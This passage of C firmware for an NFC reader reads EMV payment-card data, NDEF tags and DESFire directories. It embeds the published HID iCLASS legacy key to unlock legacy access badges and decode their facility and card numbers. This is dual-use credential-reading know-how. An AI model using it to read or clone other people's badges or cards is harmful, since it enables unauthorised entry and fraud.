    }
    ESP_LOGW(TAG, "EMV: PPSE SW=%04X len=%u", sw, rl);
    if (sw != 0x9000) { return false; }

    /* Enumerate EVERY candidate application the PPSE advertises (tag 4F) — scheme-agnostic, so a
     * Discover / D-PAS / domestic card is enumerated the same as Visa/MC — then SELECT each and read
     * the one that answers. (The old path took only the first 4F, which skipped some cards.) */
    emv_aid_ent_t cand[8];
    uint8_t ncand = emv_collect_aids(rx, rl, cand, 8);
    if (ncand == 0) { ESP_LOGW(TAG, "EMV: no AID (4F) in PPSE"); return false; }
    in->emv_app_count = ncand;
    for (uint8_t i = 0; i < ncand; i++) {
        ESP_LOGW(TAG, "EMV: PPSE app %u/%u AID %02X%02X%02X%02X%02X.. (%u B)", i + 1, ncand,
                 cand[i].aid[0], cand[i].aid[1], cand[i].aid[2], cand[i].aid[3], cand[i].aid[4], cand[i].len);
    }

    /* 2) SELECT each candidate; read the one that answers. Record the card identity (scheme / label /
     * AID / FCI tags) from whichever app yields the account data, else the first that SELECTs OK. */
    bool identified = false;
    for (uint8_t i = 0; i < ncand && !in->emv_full; i++) {
        if (emv_apdu(0x00, 0xA4, 0x04, 0x00, cand[i].aid, cand[i].len, true, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
            ESP_LOGW(TAG, "EMV: SELECT AID %u SW=%04X — skip", i + 1, sw);
            continue;
        }
        /* FCI (holds Application Label 50 / 9F12, the FCI data objects, and the PDOL 9F38) stays in rx
         * across emv_full_read, which only reads the PDOL out of it before issuing its own exchanges. */
        bool had_full = in->emv_full;
        emv_full_read(in, rx, rl);
        if (!identified || (!had_full && in->emv_full)) {  /* prefer the app that returned account data */
            identified = true;
            memcpy(in->emv_aid, cand[i].aid, cand[i].len);
            in->emv_aid_len = cand[i].len;
            emv_scheme_from_aid(cand[i].aid, cand[i].len, in->emv_scheme, sizeof in->emv_scheme);
            uint16_t labLen = 0;
            const uint8_t *lab = tlv_find(rx, rl, 0x50, &labLen);
            if (!lab || !labLen) { lab = tlv_find(rx, rl, 0x9F12, &labLen); }
            if (lab && labLen) {
                uint16_t c = (labLen < sizeof in->emv_label - 1) ? labLen : (uint16_t)(sizeof in->emv_label - 1);
                memcpy(in->emv_label, lab, c); in->emv_label[c] = '\0';
            } else { in->emv_label[0] = '\0'; }
            uint16_t a5len = 0;
            const uint8_t *a5 = tlv_find(rx, rl, 0xA5, &a5len);
            if (a5 && a5len) { tlv_list_tags(a5, a5len, in->emv_fci_tags, 8, &in->emv_fci_tag_count); }
            else             { tlv_list_tags(rx, rl, in->emv_fci_tags, 8, &in->emv_fci_tag_count); }
            in->emv_present = true;
        }
    }
    if (!in->emv_present) { return false; }   /* no candidate answered SELECT AID */

    ESP_LOGW(TAG, "EMV: scheme=%s label=%s present=1 full=%d",
             in->emv_scheme[0] ? in->emv_scheme : "-", in->emv_label[0] ? in->emv_label : "-", (int)in->emv_full);
    return true;
}

/* ====================================================================================
 * T18 — Type-4 (ISO-DEP) NDEF read.
 *
 * Reads the NDEF message off an already-ISO-DEP-activated Type-4 tag (NTAG424, DESFire with an NDEF
 * application, or any generic T4T) with the standard NFC Forum Type-4 flow over the same APDU path
 * the EMV reader uses: SELECT NDEF Tag Application (AID D2760000850101) -> SELECT CC file (E103) ->
 * READ BINARY the Capability Container -> SELECT the NDEF file named in the CC -> READ BINARY NLEN
 * then the NDEF message (chunked by the card's advertised MLe). The raw NDEF message lands at the
 * front of s_dump and in->ndef_* points the UI's shared record renderer at it. Returns true if an
 * NDEF application answered (even with an empty message). No keys / auth — this is the public NDEF
 * container any NFC phone reads.
 * ==================================================================================== */

/* READ BINARY (00 B0 offHi offLo Le) over ISO-DEP. Body (minus SW1SW2) -> rx/*rxLen, SW -> *sw. */
static ReturnCode emv_read_binary(uint16_t off, uint8_t le,
                                  uint8_t *rx, uint16_t rxCap, uint16_t *rxLen, uint16_t *sw)
{
    uint8_t cmd[5] = { 0x00, 0xB0, (uint8_t)(off >> 8), (uint8_t)(off & 0xFFu), le };
    uint8_t buf[264]; uint16_t rl = 0;
    if (rxLen) { *rxLen = 0; }
    if (sw)    { *sw = 0; }
    ReturnCode e = nfc_xchg(cmd, sizeof cmd, buf, sizeof buf, &rl, RFAL_FWT_NONE);
    if (e != ERR_NONE) { return e; }
    if (rl < 2) { return ERR_PROTO; }
    if (sw) { *sw = (uint16_t)((buf[rl - 2] << 8) | buf[rl - 1]); }
    uint16_t body = (uint16_t)(rl - 2);
    if (rx && body) { uint16_t c = (body > rxCap) ? rxCap : body; memcpy(rx, buf, c); if (rxLen) { *rxLen = c; } }
    return ERR_NONE;
}

static bool t4t_ndef_read(nocsif_nfc_info_t *in)
{
    uint8_t rx[264]; uint16_t rl = 0, sw = 0;

    /* 1) SELECT NDEF Tag Application. */
    static const uint8_t NDEF_AID[] = { 0xD2,0x76,0x00,0x00,0x85,0x01,0x01 };
    if (emv_apdu(0x00, 0xA4, 0x04, 0x00, NDEF_AID, sizeof NDEF_AID, true, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
        return false;
    }
    /* 2) SELECT the Capability Container file (E103), then READ it. */
    static const uint8_t CC_FID[] = { 0xE1, 0x03 };
    if (emv_apdu(0x00, 0xA4, 0x00, 0x0C, CC_FID, sizeof CC_FID, false, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
        return false;
    }
    if (emv_read_binary(0, 0x0F, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000 || rl < 15) {
        return false;
    }
    /* CC layout: [0..1]=CCLEN [2]=ver [3..4]=MLe [5..6]=MLc [7]=0x04 [8]=0x06 [9..10]=NDEF FileID
     *            [11..12]=max NDEF size [13]=read access [14]=write access. */
    uint16_t mle     = (uint16_t)((rx[3] << 8) | rx[4]);
    uint16_t ndefFid = (uint16_t)((rx[9] << 8) | rx[10]);
    uint16_t maxNdef = (uint16_t)((rx[11] << 8) | rx[12]);
    if (mle < 2)   { mle = 59; }                        /* conservative R-APDU chunk default   */
    if (mle > 255) { mle = 255; }                       /* keep the chunk within a 1-byte Le    */

    /* 3) SELECT the NDEF file. */
    uint8_t fid[2] = { (uint8_t)(ndefFid >> 8), (uint8_t)(ndefFid & 0xFFu) };
    if (emv_apdu(0x00, 0xA4, 0x00, 0x0C, fid, sizeof fid, false, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
        return false;
    }
    /* 4) NLEN (first 2 bytes) = NDEF message length. */
    if (emv_read_binary(0, 2, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000 || rl < 2) {
        return false;
    }
    uint16_t nlen = (uint16_t)((rx[0] << 8) | rx[1]);
    in->ndef_present = true;
    in->ndef_off     = 0;
    if (nlen == 0) { in->ndef_len = 0; s_dump_len = 0; return true; }   /* NDEF-formatted but empty */
    if (maxNdef && nlen > maxNdef)       { nlen = maxNdef; }
    if (nlen > s_dump_cap)               { nlen = (uint16_t)s_dump_cap; }

    /* 5) READ the NDEF message from offset 2, chunked by MLe. */
    uint16_t got = 0, off = 2;
    while (got < nlen) {
        uint16_t want = (uint16_t)((nlen - got) < mle ? (nlen - got) : mle);
        if (emv_read_binary(off, (uint8_t)want, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000 || rl == 0) { break; }
        uint16_t c = (rl > want) ? want : rl;
        if ((uint32_t)got + c > s_dump_cap) { c = (uint16_t)(s_dump_cap - got); }
        memcpy(s_dump + got, rx, c);
        got = (uint16_t)(got + c);
        off = (uint16_t)(off + c);
        if (c < want) { break; }                        /* short read — stop */
    }
    s_dump_len       = got;
    in->ndef_len     = got;
    in->block_size   = 16;                               /* so the memory-map grid renders cleanly */
    in->read_blocks  = (uint16_t)((got + 15) / 16);
    ESP_LOGW(TAG, "T4T NDEF: FileID=%04X NLEN=%u read=%u", ndefFid, nlen, got);
    return true;
}

/* ====================================================================================
 * T8 / T9 — MIFARE DESFire application/file enumeration + MIFARE Plus security level.
 *
 * Both are read over ISO-DEP with the NATIVE DESFire command set wrapped in ISO7816 APDUs
 * (CLA 0x90, INS = the native command, Lc/data, Le 0x00) — the "wrapping of native DESFire
 * APDUs" NXP specifies (AN11004). A wrapped frame answers with its payload then the 2-byte
 * status 0x91 <code>: 0x9100 = OK, 0x91AF = another frame follows, anything else = a DESFire
 * status (0x9D permission denied, 0xAE auth error, 0xA0 app-not-found, ...). No keys are ever
 * presented: this is the public directory any reader lists before authentication (GetVersion /
 * GetApplicationIDs need no auth; GetFileIDs/GetFileSettings are shown as "auth required" when
 * the card gates them). Runs on the NFC worker under the SD lock, like the EMV reader above.
 * ==================================================================================== */

/* One wrapped native DESFire command. Returns ERR_NONE + the DESFire status byte (SW2) in *st
 * and the payload (minus the 2 status bytes) in rx/*rxLen; ERR_PROTO if the reply isn't a
 * 0x91-framed DESFire response. ins 0xAF continues a chained (0x91AF) response. */
static ReturnCode desf_apdu(uint8_t ins, const uint8_t *data, uint8_t lc,
                            uint8_t *rx, uint16_t rxCap, uint16_t *rxLen, uint8_t *st)
{
    uint16_t sw = 0;
    if (st) { *st = 0xFFu; }
    ReturnCode e = emv_apdu(0x90, ins, 0x00, 0x00, data, lc, true, rx, rxCap, rxLen, &sw);
    if (e != ERR_NONE) { return e; }
    if ((sw >> 8) != 0x91u) { return ERR_PROTO; }    /* not a native-wrapped DESFire reply */
    if (st) { *st = (uint8_t)(sw & 0xFFu); }
    return ERR_NONE;
}

/* GET_VERSION over the wrapper, chaining the 0x91AF frames into hw[7] + sw[7]. Returns the
 * product type byte (hw[1]) or 0xFF on failure; fills hw/sw (7 bytes each, zeroed if absent). */
static uint8_t desf_get_version(uint8_t hw[7], uint8_t sw7[7])
{
    uint8_t rx[32]; uint16_t rl = 0; uint8_t st = 0xFF;
    memset(hw, 0, 7); memset(sw7, 0, 7);
    if (desf_apdu(0x60, NULL, 0, rx, sizeof rx, &rl, &st) != ERR_NONE) { return 0xFF; }
    if (rl < 7) { return 0xFF; }
    memcpy(hw, rx, 7);
    if (st == 0xAFu) {                                /* frame 2 = software version */
        if (desf_apdu(0xAF, NULL, 0, rx, sizeof rx, &rl, &st) == ERR_NONE && rl >= 7) { memcpy(sw7, rx, 7); }
        for (int g = 0; st == 0xAFu && g < 4; g++) {  /* drain any remaining frames (uid/batch), bounded */
            if (desf_apdu(0xAF, NULL, 0, rx, sizeof rx, &rl, &st) != ERR_NONE) { break; }
        }
    }
    return hw[1];
}

/* Summarise the first file's GetFileSettings body into "f<id> <type> <size>B rd:<acc>". */
static void desf_file0_str(uint8_t fid, const uint8_t *s, uint16_t n, char *out, size_t cap)
{
    static const char *const TY[5] = { "Std", "Bkup", "Val", "LinRec", "CycRec" };
    const char *ty = (n >= 1 && s[0] < 5) ? TY[s[0]] : "data";
    uint32_t sz = 0;
    if (n >= 7 && s[0] <= 1) { sz = (uint32_t)s[4] | ((uint32_t)s[5] << 8) | ((uint32_t)s[6] << 16); }
    const char *acc = "?";
    if (n >= 4) {
        uint16_t ar = (uint16_t)(s[2] | (s[3] << 8));
        uint8_t  rd = (uint8_t)((ar >> 4) & 0x0Fu);  /* read access key (0xE free, 0xF denied) */
        acc = (rd == 0x0Eu) ? "free" : (rd == 0x0Fu) ? "deny" : "key";
    }
    if (sz) { snprintf(out, cap, "f%02X %s %uB rd:%s", fid, ty, (unsigned)sz, acc); }
    else    { snprintf(out, cap, "f%02X %s rd:%s", fid, ty, acc); }
}

/* Enumerate a DESFire's directory into `in`. Assumes the card is ISO-DEP activated and hw[]/sw[]
 * come from desf_get_version (hw[1] already confirmed = 0x01 DESFire). */
static void desf_enumerate(nocsif_nfc_info_t *in, const uint8_t hw[7], const uint8_t sw7[7])
{
    in->desfire_present = true;

    const char *ev = (sw7[3] == 0x33u) ? "EV3" : (sw7[3] == 0x12u) ? "EV2"
                   : (sw7[3] == 0x01u) ? "EV1" : (sw7[3] == 0x00u) ? "D40" : "";
    uint8_t  store = hw[5];
    unsigned kb    = store ? ((1u << (store >> 1)) / 1024u) : 0u;
    if (ev[0] && kb) { snprintf(in->desfire_model, sizeof in->desfire_model, "DESFire %s \xC2\xB7 %uK", ev, kb); }
    else if (kb)     { snprintf(in->desfire_model, sizeof in->desfire_model, "DESFire \xC2\xB7 %uK", kb); }
    else             { snprintf(in->desfire_model, sizeof in->desfire_model, "MIFARE DESFire %s", ev); }
    snprintf(in->model, sizeof in->model, "%s", in->desfire_model);

    uint8_t rx[96]; uint16_t rl = 0; uint8_t st = 0xFF;

    /* Select the PICC master level (AID 000000) so GetApplicationIDs lists the whole card. */
    static const uint8_t AID0[3] = { 0x00, 0x00, 0x00 };
    (void)desf_apdu(0x5A, AID0, 3, rx, sizeof rx, &rl, &st);

    /* GetApplicationIDs (3 bytes/AID, LE), draining any 0xAF continuation. */
    uint8_t aids[90]; uint16_t na = 0;
    if (desf_apdu(0x6A, NULL, 0, rx, sizeof rx, &rl, &st) == ERR_NONE && (st == 0x00u || st == 0xAFu)) {
        uint16_t c = (rl > sizeof aids) ? (uint16_t)sizeof aids : rl;
        memcpy(aids, rx, c); na = c;
        while (st == 0xAFu && na < sizeof aids) {
            if (desf_apdu(0xAF, NULL, 0, rx, sizeof rx, &rl, &st) != ERR_NONE) { break; }
            uint16_t room = (uint16_t)(sizeof aids - na);
            uint16_t add  = (rl > room) ? room : rl;
            memcpy(aids + na, rx, add); na = (uint16_t)(na + add);
        }
        in->desfire_apps = (uint8_t)(na / 3);
        if (na >= 3) { in->desfire_aid0 = (uint32_t)aids[0] | ((uint32_t)aids[1] << 8) | ((uint32_t)aids[2] << 16); }
    }

    /* First application: list its files + read the first file's settings (if the card allows it
     * without auth — otherwise flag 0xFF "auth required"). */
    if (in->desfire_apps > 0) {
        uint8_t aid[3] = { aids[0], aids[1], aids[2] };
        if (desf_apdu(0x5A, aid, 3, rx, sizeof rx, &rl, &st) == ERR_NONE && st == 0x00u) {
            if (desf_apdu(0x6F, NULL, 0, rx, sizeof rx, &rl, &st) == ERR_NONE) {
                if (st == 0x00u) {
                    in->desfire_files = (uint8_t)rl;
                    if (rl >= 1) {
                        uint8_t fid = rx[0], fs[32]; uint16_t fl = 0; uint8_t fst = 0xFF;
                        if (desf_apdu(0xF5, &fid, 1, fs, sizeof fs, &fl, &fst) == ERR_NONE && fst == 0x00u) {
                            desf_file0_str(fid, fs, fl, in->desfire_file0, sizeof in->desfire_file0);
                        }
                    }
                } else if (st == 0x9Du || st == 0xAEu) {
                    in->desfire_files = 0xFFu;       /* enumeration gated behind an app key */
                }
            }
        }
    }

    ESP_LOGW(TAG, "DESFire: %s apps=%u aid0=%06lX files=%u (%s)", in->desfire_model,
             in->desfire_apps, (unsigned long)in->desfire_aid0,
             in->desfire_files, in->desfire_file0[0] ? in->desfire_file0 : "-");
}

/* ISO-DEP deep probe (runs after EMV comes back empty): wrapped GET_VERSION identifies the chip.
 * DESFire (product type 0x01) -> full directory enumeration (T8). MIFARE Plus (type 0x02/0x82) ->
 * security-level surface (T9: a Plus that answers GetVersion over ISO-DEP is AES-level SL3). Returns
 * true if it identified either (so the caller keeps the specific model instead of the generic one). */
static bool isodep_deep_probe(nocsif_nfc_info_t *in)
{
    uint8_t hw[7], sw7[7];
    uint8_t type = desf_get_version(hw, sw7);
    if (type == 0xFFu || hw[0] != 0x04u) { return false; }   /* not an NXP native-wrapped chip */

    /* Keep the raw version bytes for the "More details" row. */
    memcpy(in->version, hw, 7); in->version_len = 7;

    if (type == 0x01u) {                                      /* T8 — MIFARE DESFire */
        desf_enumerate(in, hw, sw7);
        return true;
    }
    if (type == 0x02u || type == 0x82u) {                    /* T9 — MIFARE Plus (EV1/EV2 GetVersion) */
        in->plus_present = true;
        in->plus_sl      = 3;                                /* ISO-DEP + AES mandatory == SL3 */
        unsigned kb = hw[5] ? ((1u << (hw[5] >> 1)) / 1024u) : 0u;
        if (kb) { snprintf(in->model, sizeof in->model, "MIFARE Plus \xC2\xB7 %uK \xC2\xB7 SL3", kb); }
        else    { snprintf(in->model, sizeof in->model, "MIFARE Plus \xC2\xB7 SL3"); }
        ESP_LOGW(TAG, "MIFARE Plus: GetVersion type=%02X -> SL3 (AES)", type);
        return true;
    }
    return false;
}

/* ====================================================================================
 * PC1 / PC2 / PC7 — iCLASS / PicoPass read (ISO15693 PHY, iClass protocol).
 *
 * The ST25R3916 reads iClass the way Flipper does: RFAL's native RFAL_MODE_POLL_PICOPASS
 * sets the picopass 1-of-4 coding + the iClass CRC preset, and we transceive raw iClass
 * frames (ACTALL / IDENTIFY / SELECT / READ / READCHECK / CHECK), doing every CRC by hand
 * (the iClass CRC differs from the ISO15693 PHY CRC the RFAL would otherwise add). PicoPass
 * does NOT answer rfalNfcDiscover's ISO15693 INVENTORY, so read_one() runs this probe only
 * after the standard auto-detect sweep saw nothing.
 *
 * Readable without a key: block 0 (CSN), 1 (config), 2 (e-purse/CC), 5 (AIA). The application
 * area (blocks 6..9) needs a key, so we diversify a dictionary of published keys per the card's
 * CSN (PC7: standard HID Kd, tried standard and elite), compute the reader MAC, and CHECK-auth.
 * A genuine standard-keyed legacy card unlocks and we read + decode its HID Wiegand credential
 * (PC2). SE / SEOS cards (AIA != FF*8) are detected and labelled "needs SAM" — decrypting their
 * SIO needs an external HID SAM, which is out of scope (loclass / elite key-gen -> desktop).
 *
 * NEVER embeds HID's proprietary 3DES transport key: when the credential block is DES/3DES
 * wrapped (block6[7] & 3 != 0) and no transport key is loaded, we label it "secured" and stop —
 * same model as Flipper. (A later increment can load a transport key from SD if the owner has one.)
 * ==================================================================================== */

/* iClass command opcodes (the wire bytes; SELECT/READCHECK carry key/parity bits OR'd in). */
#define ICLASS_CMD_ACTALL     0x0A
#define ICLASS_CMD_READ       0x0C   /* READ / IDENTIFY: {0x0C, blk, crcLo, crcHi} */
#define ICLASS_CMD_SELECT     0x81   /* 0x80 | 0x01 */
#define ICLASS_CMD_READCHECK  0x88   /* 0x80 | 0x08 (Kd); 0x18 = Kc */
#define ICLASS_CMD_CHECK      0x05   /* {0x05, NR[4], MAC[4]} */

#define ICLASS_FUSE_CRYPT     0x18   /* FUSE_CRYPT0 | FUSE_CRYPT1 — pagemap = (fuses & 0x18) >> 3 */
#define ICLASS_CFG_SR_BIT     0xA0   /* block6[0] & 0xA0 set => SIO present (SR card)             */

/* Built-in iClass key dictionary (PC7). Bounded on purpose — each entry costs a DES
 * diversification + a reader MAC + a field CHECK. The published HID legacy standard key (Kd),
 * tried as a standard key and (same bytes) under elite diversification. Site-specific elite
 * keys are not published and belong in an SD-loaded dictionary read incrementally (TODO: unify
 * with the F2 persistence store, e.g. /sd/nfc/iclass_keys.dic). */
typedef struct { uint8_t key[8]; bool elite; const char *name; } iclass_dictkey_t;
static const iclass_dictkey_t ICLASS_KEYS[] = {
    { { 0xAE,0xA6,0x84,0xA6,0xDA,0xB2,0x32,0x78 }, false, "HID legacy std" },
    { { 0xAE,0xA6,0x84,0xA6,0xDA,0xB2,0x32,0x78 }, true,  "HID legacy (elite)" },
};
#define ICLASS_NKEYS  (sizeof ICLASS_KEYS / sizeof ICLASS_KEYS[0])

/* iClass answers in well under a ms; 10 ms is a generous ceiling for the blocking call (and the
 * worst-case wait on an empty field for the ACTALL/IDENTIFY probe). */
#define ICLASS_FWT          rfalConvMsTo1fc(10)
/* We append/verify the iClass CRC by hand and drive the ISO15693 flag byte ourselves, and keep
 * the received CRC so we can verify it (iClass CRC != the ISO15693 PHY CRC the RFAL adds). */
#define ICLASS_TXRX_FLAGS   ((uint32_t)RFAL_TXRX_FLAGS_CRC_TX_MANUAL |  \
                             (uint32_t)RFAL_TXRX_FLAGS_NFCV_FLAG_MANUAL | \
                             (uint32_t)RFAL_TXRX_FLAGS_CRC_RX_KEEP)

/* One raw iClass transceive. tx[0..txLen) already carries any iClass CRC. Returns ERR_NONE +
 * the received BYTE count in *rxBytes (RFAL reports the length in bits; we divide by 8). */
static ReturnCode iclass_xchg(uint8_t *tx, uint16_t txLen, uint8_t *rx, uint16_t rxCap, uint16_t *rxBytes)
{
    uint16_t actBits = 0;
    if (rxBytes != NULL) { *rxBytes = 0; }
    ReturnCode e = s_reader->rfalTransceiveBlockingTxRx(tx, txLen, rx, rxCap, &actBits,
                                                        ICLASS_TXRX_FLAGS, ICLASS_FWT);
    if (e != ERR_NONE) { return e; }
    if (rxBytes != NULL) { *rxBytes = (uint16_t)(actBits / 8U); }
    return ERR_NONE;
}

/* iClass reads over a marginally-coupled field can glitch a bit, and with CRC_RX_KEEP the RFAL
 * hands us the raw frame without validating — so we retry a few times and only trust a CRC-valid
 * read, rather than hard-failing on a transient flip or accepting a corrupt block. */
#define ICLASS_TRIES  3

/* READ one 8-byte iClass block into out[8]. Response is data[8] + iClass CRC[2]; we verify the
 * CRC (over the 8 data bytes) and retry transient glitches. Works for the readable identity
 * blocks (0,1,2,5) and, once the card is authenticated, for the application area (6..9). */
static bool iclass_read_block(uint8_t blk, uint8_t out[8])
{
    uint8_t tx[4], rx[16]; uint16_t rl = 0;
    tx[0] = ICLASS_CMD_READ;
    tx[1] = blk;
    iclass_add_crc(tx + 1, 1);                       /* CRC covers the block byte only */
    for (int attempt = 0; attempt < ICLASS_TRIES; attempt++) {
        if (iclass_xchg(tx, 4, rx, sizeof rx, &rl) == ERR_NONE && rl >= 10 &&
            iclass_crc16(rx, 8) == (uint16_t)(rx[8] | ((uint16_t)rx[9] << 8))) {
            memcpy(out, rx, 8);
            return true;
        }
    }
    return false;
}

/* READCHECK (0x88 0x02) — returns the 8-byte e-purse (card challenge CC), no CRC. This MUST
 * precede a CHECK auth (the card uses the e-purse it just returned as the challenge). */
static bool iclass_readcheck_epurse(uint8_t epurse[8])
{
    uint8_t tx[2] = { ICLASS_CMD_READCHECK, 0x02 }; uint8_t rx[16]; uint16_t rl = 0;
    for (int attempt = 0; attempt < ICLASS_TRIES; attempt++) {
        if (iclass_xchg(tx, 2, rx, sizeof rx, &rl) == ERR_NONE && rl >= 8) {
            memcpy(epurse, rx, 8);
            return true;
        }
    }
    return false;
}

/* CHECK a reader MAC (one dictionary key). The card replies with its own 4-byte MAC iff the
 * reader MAC was valid — any 4-byte answer means the key authenticated. */
static bool iclass_check_mac(const uint8_t mac[4])
{
    uint8_t tx[9]; uint8_t rx[16]; uint16_t rl = 0;
    tx[0] = ICLASS_CMD_CHECK;
    memset(tx + 1, 0, 4);                            /* NR = 0 (we are not replaying) */
    memcpy(tx + 5, mac, 4);
    if (iclass_xchg(tx, 9, rx, sizeof rx, &rl) != ERR_NONE || rl < 4) { return false; }
    return true;
}

/* PC2 — decode an HID Wiegand credential from an un-encrypted application area (legacy card,
 * block6[7] & 3 == None). Block 7 holds the Wiegand bits right-justified behind a single leading
 * '1' guard bit; we strip leading zeros + that guard, then parse by bit length. Encrypted blocks
 * (DES/3DES) are not decoded — we never hold HID's transport key (caller sets hid_secured). */
static void iclass_decode_hid(const uint8_t blk6[8], const uint8_t blk7[8], nocsif_nfc_info_t *in)
{
    uint8_t enc = blk6[7] & 0x03U;                   /* 0=None, 1=DES, 2=3DES */
    if (enc != 0) { in->hid_secured = true; return; } /* wrapped — needs the HID transport key */

    uint64_t v = 0;
    for (int i = 0; i < 8; i++) { v = (v << 8) | blk7[i]; }
    if (v == 0) { return; }                          /* empty credential block */

    int msb = 63; while (msb > 0 && ((v >> msb) & 1ULL) == 0) { msb--; }
    uint16_t wbits  = (uint16_t)msb;                 /* payload bits below the leading guard '1' */
    uint64_t payload = (msb < 64) ? (v & (((uint64_t)1 << msb) - 1)) : v;
    if (wbits == 0) { return; }

    in->hid_present = true;
    in->hid_bits    = wbits;
    switch (wbits) {
        case 26:                                     /* HID H10301 — FC 8, CN 16 */
            snprintf(in->hid_format, sizeof in->hid_format, "H10301");
            in->hid_fc = (uint32_t)((payload >> 17) & 0xFFU);
            in->hid_cn = (uint32_t)((payload >> 1)  & 0xFFFFU);
            break;
        case 35:                                     /* HID Corporate 1000 — FC 12, CN 20 */
            snprintf(in->hid_format, sizeof in->hid_format, "Corporate 1000");
            in->hid_fc = (uint32_t)((payload >> 22) & 0xFFFU);
            in->hid_cn = (uint32_t)((payload >> 2)  & 0xFFFFFU);
            break;
        case 37:                                     /* HID H10304 — FC 16, CN 19 */
            snprintf(in->hid_format, sizeof in->hid_format, "H10304");
            in->hid_fc = (uint32_t)((payload >> 20) & 0xFFFFU);
            in->hid_cn = (uint32_t)((payload >> 1)  & 0x7FFFFU);
            break;
        default:                                     /* unknown length — report raw bits, no FC/CN */
            snprintf(in->hid_format, sizeof in->hid_format, "raw %u-bit", (unsigned)wbits);
            break;
    }
}

/* Lay an 8-byte iClass block into the dump image at its natural offset (block N at N*8) so the
 * memory-map grid renders a sane layout, and extend read_blocks to cover it. */
static void iclass_stash_block(nocsif_nfc_info_t *in, uint8_t blk, const uint8_t data[8])
{
    size_t off = (size_t)blk * 8U;
    if (s_dump == NULL || off + 8U > s_dump_cap) { return; }
    memcpy(s_dump + off, data, 8);
    if (off + 8U > s_dump_len) { s_dump_len = off + 8U; }
    if (blk + 1 > in->read_blocks) { in->read_blocks = (uint16_t)(blk + 1); }
}

/* PC1/PC2/PC7 — probe for and fully read an iCLASS / PicoPass card. Manages its own field + mode
 * (PicoPass is invisible to rfalNfcDiscover). Returns true iff a card activated and was published;
 * leaves the field off. Assumes bring-up done + the SD lock held (called from read_one). */
static bool iclass_probe_read(bool mark_reading)
{
    if (s_reader == NULL) { return false; }

    /* Switch the front-end to PicoPass (1-of-4 coding, iClass CRC preset) and energize. */
    s_reader->rfalFieldOff();
    vTaskDelay(pdMS_TO_TICKS(2));
    if (s_reader->rfalSetMode(RFAL_MODE_POLL_PICOPASS, RFAL_BR_26p48, RFAL_BR_26p48) != ERR_NONE) {
        return false;
    }
    if (s_reader->rfalFieldOnAndStartGT() != ERR_NONE) { s_reader->rfalFieldOff(); return false; }
    vTaskDelay(pdMS_TO_TICKS(1));

    uint8_t tx[12], rx[32]; uint16_t rl = 0;

    /* ACTALL — wake every card in the field (SOF reply; collisions possible, result ignored). */
    tx[0] = ICLASS_CMD_ACTALL;
    (void)iclass_xchg(tx, 1, rx, sizeof rx, &rl);

    /* IDENTIFY ({0x0C,0x00,0x73,0x33}) == READ block 0 — anticollision CSN[8] + CRC. No CRC-valid
     * answer after the retries => no iClass card here, bail (lets a normal scan continue). */
    uint8_t anticoll[8];
    if (!iclass_read_block(0x00, anticoll)) {
        s_reader->rfalFieldOff();
        return false;
    }

    /* SELECT ({0x81, CSN[8]}, no CRC on tx) — real CSN[8] + CRC. */
    uint8_t csn[8]; bool selected = false;
    tx[0] = ICLASS_CMD_SELECT; memcpy(tx + 1, anticoll, 8);
    for (int attempt = 0; attempt < ICLASS_TRIES && !selected; attempt++) {
        if (iclass_xchg(tx, 9, rx, sizeof rx, &rl) == ERR_NONE && rl >= 10 &&
            iclass_crc16(rx, 8) == (uint16_t)(rx[8] | ((uint16_t)rx[9] << 8))) {
            memcpy(csn, rx, 8);
            selected = true;
        }
    }
    if (!selected) { s_reader->rfalFieldOff(); return false; }

    /* A card is selected — publish READING and build the result snapshot. */
    if (mark_reading) {
        set_scan_state(NOCSIF_NFC_SCAN_READING);
        publish_status("read");
        publish_readout("Reading\xE2\x80\xA6");
    }

    nocsif_nfc_info_t *in = info_begin();
    in->present        = true;
    in->iclass_present = true;
    in->family         = NOCSIF_NFC_FAM_PICOPASS;
    in->iclass_key_idx = -1;
    in->block_size     = 8;
    in->block_count    = 10;                         /* an iClass 2K page is 10 blocks (0..9) in AA1 */
    in->mem_bytes      = 0;                          /* geometry shown via blocks, not a user-byte count */
    memcpy(in->uid, csn, 8); in->uid_len = 8;
    snprintf(in->tech,     sizeof in->tech,     "iClass");
    snprintf(in->standard, sizeof in->standard, "ISO15693 PHY / iClass (PicoPass)");

    s_dump_len = 0;
    if (s_dump != NULL && s_dump_cap >= 80) { memset(s_dump, 0, 80); }
    iclass_stash_block(in, 0, csn);

    /* Config (block 1) — fuses give the key-state (pagemap); app_limit etc. ride in the dump. */
    uint8_t cfg[8]; bool have_cfg = iclass_read_block(1, cfg);
    if (have_cfg) {
        iclass_stash_block(in, 1, cfg);
        in->iclass_pagemap = (uint8_t)((cfg[7] & ICLASS_FUSE_CRYPT) >> 3);
    }

    /* AIA (block 5) decides the family: FF*8 => Legacy/SR (standard-keyed, our target); anything
     * else => SE/SEOS, whose credential needs an external HID SAM (out of scope — detect + label). */
    uint8_t aia[8]; bool have_aia = iclass_read_block(5, aia);
    bool legacy = false;
    if (have_aia) {
        iclass_stash_block(in, 5, aia);
        legacy = (memcmp(aia, "\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF", 8) == 0);
    }
    /* e-purse (block 2, CC) — readable and needed as the auth challenge. */
    uint8_t epurse[8]; bool have_cc = iclass_read_block(2, epurse);
    if (have_cc) { iclass_stash_block(in, 2, epurse); }

    if (!legacy) {
        in->iclass_se = true;
        snprintf(in->iclass_type, sizeof in->iclass_type, "iCLASS SE \xC2\xB7 needs SAM");
        snprintf(in->model, sizeof in->model, "iCLASS SE / SEOS");
    } else {
        snprintf(in->iclass_type, sizeof in->iclass_type, "iCLASS Legacy");
        snprintf(in->model, sizeof in->model, "iCLASS Legacy / PicoPass");

        /* PC7 — standard + elite dictionary auth, then read the application area (blocks 6..9). */
        if (have_cc) {
            /* Re-read the e-purse via READCHECK to open the auth sequence the card expects. */
            uint8_t cc[8];
            if (iclass_readcheck_epurse(cc)) { memcpy(epurse, cc, 8); }

            uint8_t ccnr[12]; memcpy(ccnr, epurse, 8); memset(ccnr + 8, 0, 4);
            for (size_t k = 0; k < ICLASS_NKEYS; k++) {
                uint8_t div_key[8], mac[4];
